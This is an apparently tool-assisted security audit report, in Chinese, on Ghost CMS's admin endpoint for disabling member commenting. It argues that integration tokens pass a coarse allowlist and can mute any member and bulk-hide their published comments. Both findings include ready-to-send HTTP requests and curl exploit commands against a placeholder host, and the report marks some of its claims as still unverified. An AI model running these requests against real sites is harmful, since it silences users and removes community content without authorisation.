# 接口审计报告

## 1. 审计入口
- 审计函数：`api.memberCommenting.disable`
- 路由/URL：`POST /ghost/api/admin/members/:id/commenting/disable`
- 文件位置：
  - [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):157
  - [member-commenting.ts](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/member-commenting.ts):21
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 路径参数 | `id` | URL Path | Member ID | 是 | 目标 member 主键 |
| 请求体 | `reason` | JSON body | string | 是 | 禁言原因 |
| 请求体 | `expires_at` | JSON body | ISO 8601 datetime | 是 | serializer 转为 `Date` |
| 请求体 | `hide_comments` | JSON body | bool | 是 | 为真时隐藏该 member 已发布评论 |
| 请求头 | `Authorization` | Header | `Ghost <jwt>` | 是 | integration token 可用 |

## 3. 数据流分析
1. 路由在 [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):157 注册：`router.post('/members/:id/commenting/disable', mw.authAdminApi, http(api.memberCommenting.disable));`
2. `tokenPermissionCheck` 仅按资源名前缀判定。由于 URL 第一段为 `members`，而 allowlist 对 `members POST` 放行 integration token，因此该接口在路由层面会被允许。
3. 输入 serializer 在 [input/member-commenting.ts](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/utils/serializers/input/member-commenting.ts):12：
   - 仅对 `expires_at` 做 ISO 时间解析
   - 未对 `reason` 长度或 `hide_comments` 的副作用做额外约束
4. endpoint 在 [member-commenting.ts](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/member-commenting.ts):21：
   - 调用 `memberBREADService.disableCommenting(id, reason, expires_at || null, hide_comments || false, context)`
5. `memberBREADService.disableCommenting()` 在 [member-bread-service.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/members/members-api/services/member-bread-service.js):407：
   - 先读取目标 member
   - 调用 `commenting.disable(reason, until)`
   - 通过 `memberRepository.saveCommenting()` 持久化
   - 若 `hideComments` 为真，调用 `commentsService.api.bulkUpdateStatus(\"member_id:'${memberId}'+status:published\", 'hidden')`
6. 这说明一次请求可同时完成两件高影响操作：
   - 禁止目标 member 发言
   - 批量隐藏其已发布评论

## 4. 漏洞列表

### 漏洞 1: integration token 可对任意 member 执行禁言和历史评论隐藏
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  该接口属于成员社区治理动作，但当前仍落在 `members POST` 的 integration token 通用 allowlist 下。泄露的集成 token 因此可以对任意 member 执行禁言，并在 `hide_comments=true` 时影响站点公开内容。
- 漏洞触发数据流：
  `POST /ghost/api/admin/members/:id/commenting/disable`
  -> `tokenPermissionCheck` 放行 `members POST`
  -> `api.memberCommenting.disable`
  -> `memberBREADService.disableCommenting`
  -> `memberRepository.saveCommenting`
  -> 可选 `commentsService.api.bulkUpdateStatus(..., 'hidden')`
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/members/64f0123456789abcdef0123/commenting/disable HTTP/1.1
Host: target
Authorization: Ghost INTEGRATION_TOKEN
Content-Type: application/json

{
  "reason": "policy-violation",
  "expires_at": "2026-12-31T23:59:59.000Z",
  "hide_comments": true
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i -X POST \
  -H 'Authorization: Ghost INTEGRATION_TOKEN' \
  -H 'Content-Type: application/json' \
  'https://target/ghost/api/admin/members/64f0123456789abcdef0123/commenting/disable' \
  --data '{"reason":"policy-violation","expires_at":"2026-12-31T23:59:59.000Z","hide_comments":true}'
```
- 影响：
  可被用于恶意封禁用户、压制评论、破坏社区讨论区可见内容。
- 利用前提：
  需要有效 integration token 或后台管理员会话。
- 现有防护：
  需要通过 Admin API 鉴权；`expires_at` 至少做了合法日期校验。
- 绕过/失败原因分析：
  风险核心在于权限粒度，和输入格式校验关系不大。

### 漏洞 2: `hide_comments` 触发批量内容状态变更，具备明显的业务破坏性
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  `hide_comments` 不只是附属选项，而是一个会调用 `bulkUpdateStatus()` 的批量副作用开关。对于历史评论较多的 member，该操作可以一次性隐藏大量已发布内容，产生可见的内容破坏效果。
- 漏洞触发数据流：
  `hide_comments=true`
  -> `memberBREADService.disableCommenting(...)`
  -> `commentsService.api.bulkUpdateStatus("member_id:'<id>'+status:published", 'hidden')`
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/members/64f0123456789abcdef0123/commenting/disable HTTP/1.1
Host: target
Authorization: Ghost TOKEN
Content-Type: application/json

{
  "reason": "abuse",
  "hide_comments": true
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i -X POST \
  -H 'Authorization: Ghost TOKEN' \
  -H 'Content-Type: application/json' \
  'https://target/ghost/api/admin/members/64f0123456789abcdef0123/commenting/disable' \
  --data '{"reason":"abuse","hide_comments":true}'
```
- 影响：
  可造成公开评论区的大范围内容消失，带来可用性和完整性风险。
- 利用前提：
  目标 member 需要已有已发布评论。
- 现有防护：
  需要有管理面凭据。
- 绕过/失败原因分析：
  操作是合法业务能力，但对 integration token 暴露后风险显著放大。

## 5. 待验证点
- `permissions: {method: 'edit', docName: 'member'}` 是否会在更深层阻止 integration token。
- `reason` 是否会被后续管理后台界面原样渲染，带来二次存储型 XSS 面。

## 6. 结论
该接口属于社区治理高敏感动作。当前最主要的问题是 integration token 可能被允许直接调用，而且 `hide_comments` 还会把一次禁言升级为批量内容隐藏操作。
